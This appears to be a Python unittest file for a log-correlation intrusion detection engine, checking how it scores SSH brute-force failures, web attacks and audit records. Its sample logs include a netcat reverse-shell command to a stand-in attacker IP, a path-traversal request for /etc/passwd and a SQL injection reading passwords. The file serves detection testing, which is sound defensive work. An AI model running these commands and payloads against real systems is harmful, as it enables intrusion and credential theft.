import unittest

from database.db import SessionLocal, engine as db_engine, init_db
from database.models import AgentStatus, BlockedIP, Command, LogEntry, RawLog
from engine.central_engine import CentralEngine


def reset_db():
    init_db()
    session = SessionLocal()
    try:
        session.query(Command).delete()
        session.query(RawLog).delete()
        session.query(BlockedIP).delete()
        session.query(LogEntry).delete()
        session.query(AgentStatus).delete()
        session.commit()
    finally:
        session.close()


class CorrelationTests(unittest.TestCase):
    def setUp(self):
        reset_db()
        self.engine = CentralEngine()

    def tearDown(self):
        db_engine.dispose()

    def test_repeated_auth_failures_raise_correlation_reason(self):
        accepted, alerts = self.engine.ingest_logs(
            [
                {
                    "log_type": "auth",
                    "source": "journal:ssh.service",
                    "content": "Failed password for invalid user admin from 203.0.113.44 port 22 ssh2",
                    "content_hash": "a1",
                },
                {
                    "log_type": "auth",
                    "source": "journal:ssh.service",
                    "content": "Failed password for invalid user admin from 203.0.113.44 port 22 ssh2",
                    "content_hash": "a2",
                },
                {
                    "log_type": "auth",
                    "source": "journal:ssh.service",
                    "content": "Failed password for invalid user admin from 203.0.113.44 port 22 ssh2",
                    "content_hash": "a3",
                },
            ],
            "demo-agent",
            "lab-host",
        )

        session = SessionLocal()
        try:
            latest = session.query(LogEntry).order_by(LogEntry.id.desc()).first()
            self.assertEqual(alerts, 3)
            self.assertIn("Correlated repeated auth failures", latest.reason)
            self.assertGreaterEqual(latest.score, 0.9)
        finally:
            session.close()

    def test_cross_source_activity_escalates_audit_event(self):
        accepted, _ = self.engine.ingest_logs(
            [
                {
                    "log_type": "web",
                    "source": "/var/log/apache2/access.log",
                    "content": '203.0.113.44 - - [30/Mar/2026] "GET /../../etc/passwd HTTP/1.1" 403 212',
                    "content_hash": "w1",
                },
                {
                    "log_type": "audit",
                    "source": "/var/log/audit/audit.log",
                    "content": 'type=EXECVE msg=audit(...): argc=3 a0="/bin/bash" a1="-c" a2="nc -e /bin/bash 203.0.113.44 4444"',
                    "content_hash": "u1",
                },
            ],
            "demo-agent",
            "lab-host",
        )

        session = SessionLocal()
        try:
            self.assertEqual(accepted, 2)
            latest = session.query(LogEntry).order_by(LogEntry.id.desc()).first()
            self.assertIn("Cross-source escalation", latest.reason)
            self.assertIn("Host-level multi-stage attack pattern", latest.reason)
            self.assertGreaterEqual(latest.score, 0.9)
        finally:
            session.close()

    def test_benign_logs_remain_normal(self):
        accepted, alerts = self.engine.ingest_logs(
            [
                {
                    "log_type": "web",
                    "source": "/var/log/apache2/access.log",
                    "content": '198.51.100.10 - - [01/Apr/2026:16:38:52 +0300] "GET /health HTTP/1.1" 200 96 "-" "curl/8.0"',
                    "content_hash": "b1",
                },
                {
                    "log_type": "syslog",
                    "source": "/var/log/syslog",
                    "content": "Apr 01 16:38:44 lab-host systemd[1]: Started Session cleanup of temporary directories.",
                    "content_hash": "b2",
                },
            ],
            "demo-agent",
            "lab-host",
        )

        session = SessionLocal()
        try:
            statuses = [entry.status for entry in session.query(LogEntry).order_by(LogEntry.id.asc()).all()]
            self.assertEqual(accepted, 2)
            self.assertEqual(alerts, 0)
            self.assertEqual(statuses, ["Normal", "Normal"])
        finally:
            session.close()

    def test_encoded_web_attack_and_followup_audit_are_handled_correctly(self):
        accepted, alerts = self.engine.ingest_logs(
            [
                {
                    "log_type": "web",
                    "source": "/var/log/apache2/access.log",
                    "content": '203.0.113.44 - - [30/Mar/2026] "GET /index.php?id=1%20UNION%20SELECT%20password%20FROM%20users HTTP/1.1" 200 512',
                    "content_hash": "c1",
                },
                {
                    "log_type": "audit",
                    "source": "/var/log/audit/audit.log",
                    "content": 'type=SERVICE_START msg=audit(1711960711.101:212): unit=cron.service result=success hostname=lab-host',
                    "content_hash": "c2",
                },
            ],
            "demo-agent",
            "lab-host",
        )

        session = SessionLocal()
        try:
            statuses = [entry.status for entry in session.query(LogEntry).order_by(LogEntry.id.asc()).all()]
            events = [entry.event for entry in session.query(LogEntry).order_by(LogEntry.id.asc()).all()]
            self.assertEqual(accepted, 2)
            self.assertEqual(alerts, 1)
            self.assertEqual(statuses, ["Attack", "Normal"])
            self.assertEqual(events[0], "SQL Injection")
            self.assertEqual(events[1], "Audit Log Activity")
        finally:
            session.close()


if __name__ == "__main__":
    unittest.main()
